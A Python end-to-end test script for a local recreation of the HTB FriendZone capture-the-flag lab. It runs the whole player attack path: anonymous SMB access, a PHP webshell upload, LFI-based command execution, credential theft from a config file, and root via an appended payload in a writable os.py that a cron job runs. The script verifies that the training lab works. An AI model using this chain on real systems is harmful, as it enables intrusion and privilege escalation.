#!/usr/bin/env python3
"""External player-path E2E and business-boundary verification for HTB FriendZone."""

import json
import os
import re
import socket
import ssl
import subprocess
import sys
import tempfile
import time
from pathlib import Path

import paramiko
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

ROOT_DIR = Path(__file__).resolve().parents[3]
MANIFEST_PATH = ROOT_DIR / "labs" / "friendzone" / "flags" / "manifest.json"
CHALLENGES_DIR = ROOT_DIR / "challenges"

TARGET_HOST = os.environ.get("FRIENDZONE_HOST", "127.0.0.1")
HTTP_PORT = int(os.environ.get("FRIENDZONE_HTTP_PORT", "80"))
HTTPS_PORT = int(os.environ.get("FRIENDZONE_HTTPS_PORT", "443"))
DNS_PORT = int(os.environ.get("FRIENDZONE_DNS_PORT", "53"))
SSH_PORT = int(os.environ.get("FRIENDZONE_SSH_PORT", "22"))
SMB_PORT = int(os.environ.get("FRIENDZONE_SMB_PORT", "445"))


def check_manifest_and_challenges() -> dict[str, str]:
    manifest = json.loads(MANIFEST_PATH.read_text(encoding="utf-8"))
    flags = {item["id"]: item["value"] for item in manifest["flags"]}
    assert "user" in flags and "root" in flags, "Manifest missing user/root flags"

    web_md = (CHALLENGES_DIR / "friendzone-web" / "FriendZone 服务枚举与文件包含.md").read_text(encoding="utf-8")
    root_md = (CHALLENGES_DIR / "friendzone-root" / "FriendZone 权限提升与任务劫持.md").read_text(encoding="utf-8")

    assert flags["user"] in web_md, "User flag mismatch in friendzone-web challenge"
    assert flags["user"] in root_md, "User flag mismatch in friendzone-root challenge"
    assert flags["root"] in root_md, "Root flag mismatch in friendzone-root challenge"
    print("[PASS] Manifest and Challenge quiz answers are synchronized")
    return flags


def https_req(method: str, vhost: str, path: str, **kwargs) -> requests.Response:
    url = f"https://{TARGET_HOST}:{HTTPS_PORT}{path}"
    headers = kwargs.pop("headers", {})
    headers["Host"] = vhost
    return requests.request(method, url, headers=headers, verify=False, timeout=10, **kwargs)


def check_normal_business_and_rabbitholes() -> None:
    r = requests.get(f"http://{TARGET_HOST}:{HTTP_PORT}/", timeout=10)
    assert r.status_code == 200 and "friendzoneportal.red" in r.text

    r_rob = requests.get(f"http://{TARGET_HOST}:{HTTP_PORT}/robots.txt", timeout=10)
    assert r_rob.status_code == 200 and "seriously" in r_rob.text

    r_fz = https_req("GET", "friendzone.red", "/")
    assert r_fz.status_code == 200 and "FriendZone" in r_fz.text

    r_js = https_req("GET", "friendzone.red", "/js/js/")
    assert r_js.status_code == 200 and "times and zones" in r_js.text

    r_portal = https_req("GET", "friendzoneportal.red", "/")
    assert r_portal.status_code == 200 and "FriendZone Portal" in r_portal.text

    r_padmin = https_req(
        "POST",
        "admin.friendzoneportal.red",
        "/login.php",
        data={"username": "admin", "password": "WORKWORKHhallelujah@#"},
    )
    assert r_padmin.status_code == 200 and "not developed yet" in r_padmin.text

    r_up_get = https_req("GET", "uploads.friendzone.red", "/upload.php")
    assert r_up_get.status_code == 200 and "HOOOOOOMAN" in r_up_get.text

    r_up_post = https_req("POST", "uploads.friendzone.red", "/upload.php", data={"image": "test.jpg"})
    assert r_up_post.status_code == 200 and "Uploaded successfully" in r_up_post.text

    r_hr = https_req("GET", "hr.friendzone.red", "/")
    assert r_hr.status_code == 404

    r_unauth = https_req("GET", "administrator1.friendzone.red", "/dashboard.php")
    assert r_unauth.status_code == 200 and "please login" in r_unauth.text
    print("[PASS] Normal business pages, rabbit holes, and unauth boundary verified")


def check_tls_and_dns() -> None:
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with socket.create_connection((TARGET_HOST, HTTPS_PORT), timeout=10) as sock:
        with ctx.wrap_socket(sock, server_hostname="friendzone.red") as ssock:
            cert = ssock.getpeercert(binary_form=False)
            # When CERT_NONE is used, getpeercert() returns empty dict; verify via openssl s_client
    out = subprocess.check_output(
        ["openssl", "s_client", "-connect", f"{TARGET_HOST}:{HTTPS_PORT}", "-servername", "friendzone.red"],
        input="",
        stderr=subprocess.DEVNULL,
        text=True,
        timeout=10,
    )
    assert "CN=friendzone.red" in out or "CN = friendzone.red" in out, "TLS cert CN=friendzone.red not found"

    axfr1 = subprocess.check_output(
        ["dig", "axfr", "friendzone.red", f"@{TARGET_HOST}", "-p", str(DNS_PORT)],
        text=True,
        timeout=10,
    )
    assert "administrator1.friendzone.red." in axfr1
    assert "uploads.friendzone.red." in axfr1

    axfr2 = subprocess.check_output(
        ["dig", "axfr", "friendzoneportal.red", f"@{TARGET_HOST}", "-p", str(DNS_PORT)],
        text=True,
        timeout=10,
    )
    assert "admin.friendzoneportal.red." in axfr2
    print("[PASS] TLS CN=friendzone.red and DNS AXFR zone transfers verified")


def run_player_e2e(flags: dict[str, str]) -> None:
    # 1. SMB enumeration & creds.txt
    shares_out = subprocess.check_output(
        ["smbclient", "-N", "-p", str(SMB_PORT), "-L", f"//{TARGET_HOST}"],
        text=True,
        stderr=subprocess.STDOUT,
        timeout=15,
    )
    assert "general" in shares_out and "Development" in shares_out and "Files" in shares_out

    with tempfile.TemporaryDirectory() as tmpdir:
        creds_local = Path(tmpdir) / "creds.txt"
        subprocess.check_call(
            ["smbclient", "-N", "-p", str(SMB_PORT), f"//{TARGET_HOST}/general", "-c", f"get creds.txt {creds_local}"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=15,
        )
        creds_text = creds_local.read_text(encoding="utf-8")
        m = re.search(r"admin:(\S+)", creds_text)
        assert m, f"Failed to parse admin creds from {creds_text}"
        admin_pass = m.group(1)

        # Upload PHP webshell to Development share
        shell_name = "fz_e2e_shell"
        shell_local = Path(tmpdir) / f"{shell_name}.php"
        shell_local.write_text("<?php if(isset($_GET['cmd'])){ system($_GET['cmd']); } ?>", encoding="utf-8")
        subprocess.check_call(
            [
                "smbclient",
                "-N",
                "-p",
                str(SMB_PORT),
                f"//{TARGET_HOST}/Development",
                "-c",
                f"put {shell_local} {shell_name}.php",
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=15,
        )

    # 2. Admin login + LFI + RCE
    sess = requests.Session()
    r_login = sess.post(
        f"https://{TARGET_HOST}:{HTTPS_PORT}/login.php",
        headers={"Host": "administrator1.friendzone.red"},
        data={"username": "admin", "password": admin_pass},
        verify=False,
        timeout=10,
    )
    assert r_login.status_code == 200 and "FriendZoneAuth" in sess.cookies

    r_dash_ts = sess.get(
        f"https://{TARGET_HOST}:{HTTPS_PORT}/dashboard.php?image_id=a.jpg&pagename=timestamp",
        headers={"Host": "administrator1.friendzone.red"},
        verify=False,
        timeout=10,
    )
    assert "Final Access timestamp is" in r_dash_ts.text

    # Verify php://filter LFI source disclosure
    r_lfi_src = sess.get(
        f"https://{TARGET_HOST}:{HTTPS_PORT}/dashboard.php",
        headers={"Host": "administrator1.friendzone.red"},
        params={"image_id": "a.jpg", "pagename": "php://filter/convert.base64-encode/resource=timestamp"},
        verify=False,
        timeout=10,
    )
    assert "PD9waHAKZWNobyAiRmluYWwgQWNjZXNzIHRpbWVzdGFtcCBpcyAi" in r_lfi_src.text

    # Trigger uploaded webshell via LFI
    r_user = sess.get(
        f"https://{TARGET_HOST}:{HTTPS_PORT}/dashboard.php",
        headers={"Host": "administrator1.friendzone.red"},
        params={"image_id": "a.jpg", "pagename": f"../../../etc/Development/{shell_name}", "cmd": "cat /home/friend/user.txt"},
        verify=False,
        timeout=10,
    )
    assert flags["user"] in r_user.text, f"User flag not found in LFI RCE output: {r_user.text}"
    print("[PASS] User Flag obtained via SMB + DNS + Admin Login + LFI RCE")

    # Verify www-data cannot read /root/root.txt
    r_root_deny = sess.get(
        f"https://{TARGET_HOST}:{HTTPS_PORT}/dashboard.php",
        headers={"Host": "administrator1.friendzone.red"},
        params={"image_id": "a.jpg", "pagename": f"../../../etc/Development/{shell_name}", "cmd": "cat /root/root.txt 2>&1 || echo DENIED"},
        verify=False,
        timeout=10,
    )
    assert flags["root"] not in r_root_deny.text and "DENIED" in r_root_deny.text

    # Read /var/www/mysql_data.conf
    r_conf = sess.get(
        f"https://{TARGET_HOST}:{HTTPS_PORT}/dashboard.php",
        headers={"Host": "administrator1.friendzone.red"},
        params={"image_id": "a.jpg", "pagename": f"../../../etc/Development/{shell_name}", "cmd": "cat /var/www/mysql_data.conf"},
        verify=False,
        timeout=10,
    )
    m_user = re.search(r"db_user=(\S+)", r_conf.text)
    m_pass = re.search(r"db_pass=(\S+)", r_conf.text)
    assert m_user and m_pass, "Failed to parse mysql_data.conf"
    ssh_user, ssh_pass = m_user.group(1), m_pass.group(1)

    # Clean up uploaded webshell via SMB
    subprocess.check_call(
        ["smbclient", "-N", "-p", str(SMB_PORT), f"//{TARGET_HOST}/Development", "-c", f"del {shell_name}.php"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        timeout=15,
    )

    # 3. SSH as friend -> Python os.py hijack -> Root Flag
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(TARGET_HOST, port=SSH_PORT, username=ssh_user, password=ssh_pass, timeout=15)
    try:
        _, stdout, _ = client.exec_command("cat /opt/server_admin/reporter.py")
        reporter = stdout.read().decode()
        assert "import os" in reporter

        _, stdout, _ = client.exec_command("test -w /usr/lib/python3.12/os.py && echo WRITABLE")
        assert stdout.read().decode().strip() == "WRITABLE"

        # Backup os.py and append payload that writes root.txt to /tmp/.fz_e2e_root
        _, cp_out, _ = client.exec_command("cp /usr/lib/python3.12/os.py /tmp/.os.py.bak")
        cp_out.channel.recv_exit_status()
        payload = (
            "\ntry:\n"
            "    if geteuid() == 0:\n"
            "        import builtins as _b\n"
            "        with _b.open('/root/root.txt', 'r') as _rf, _b.open('/tmp/.fz_e2e_root', 'w') as _wf:\n"
            "            _wf.write(_rf.read())\n"
            "except Exception:\n"
            "    pass\n"
        )
        sftp = client.open_sftp()
        with sftp.open("/usr/lib/python3.12/os.py", "a") as f:
            f.write(payload)
        sftp.close()

        # Wait up to 75s for 1-minute root cron to execute reporter.py
        root_flag = ""
        for _ in range(25):
            _, stdout, _ = client.exec_command("cat /tmp/.fz_e2e_root 2>/dev/null || true")
            content = stdout.read().decode().strip()
            if flags["root"] in content:
                root_flag = content
                break
            time.sleep(3)

        # Restore os.py and clean temp files
        client.exec_command("cp /tmp/.os.py.bak /usr/lib/python3.12/os.py && rm -f /tmp/.os.py.bak /tmp/.fz_e2e_root")
        assert flags["root"] in root_flag, "Root flag not captured via cron os.py hijack within 75s"
        print("[PASS] Root Flag obtained via SSH + cron /opt/server_admin/reporter.py + writable os.py")
    finally:
        client.close()


def main() -> int:
    flags = check_manifest_and_challenges()
    check_normal_business_and_rabbitholes()
    check_tls_and_dns()
    run_player_e2e(flags)
    print("[SUCCESS] All FriendZone E2E checks passed!")
    return 0


if __name__ == "__main__":
    sys.exit(main())
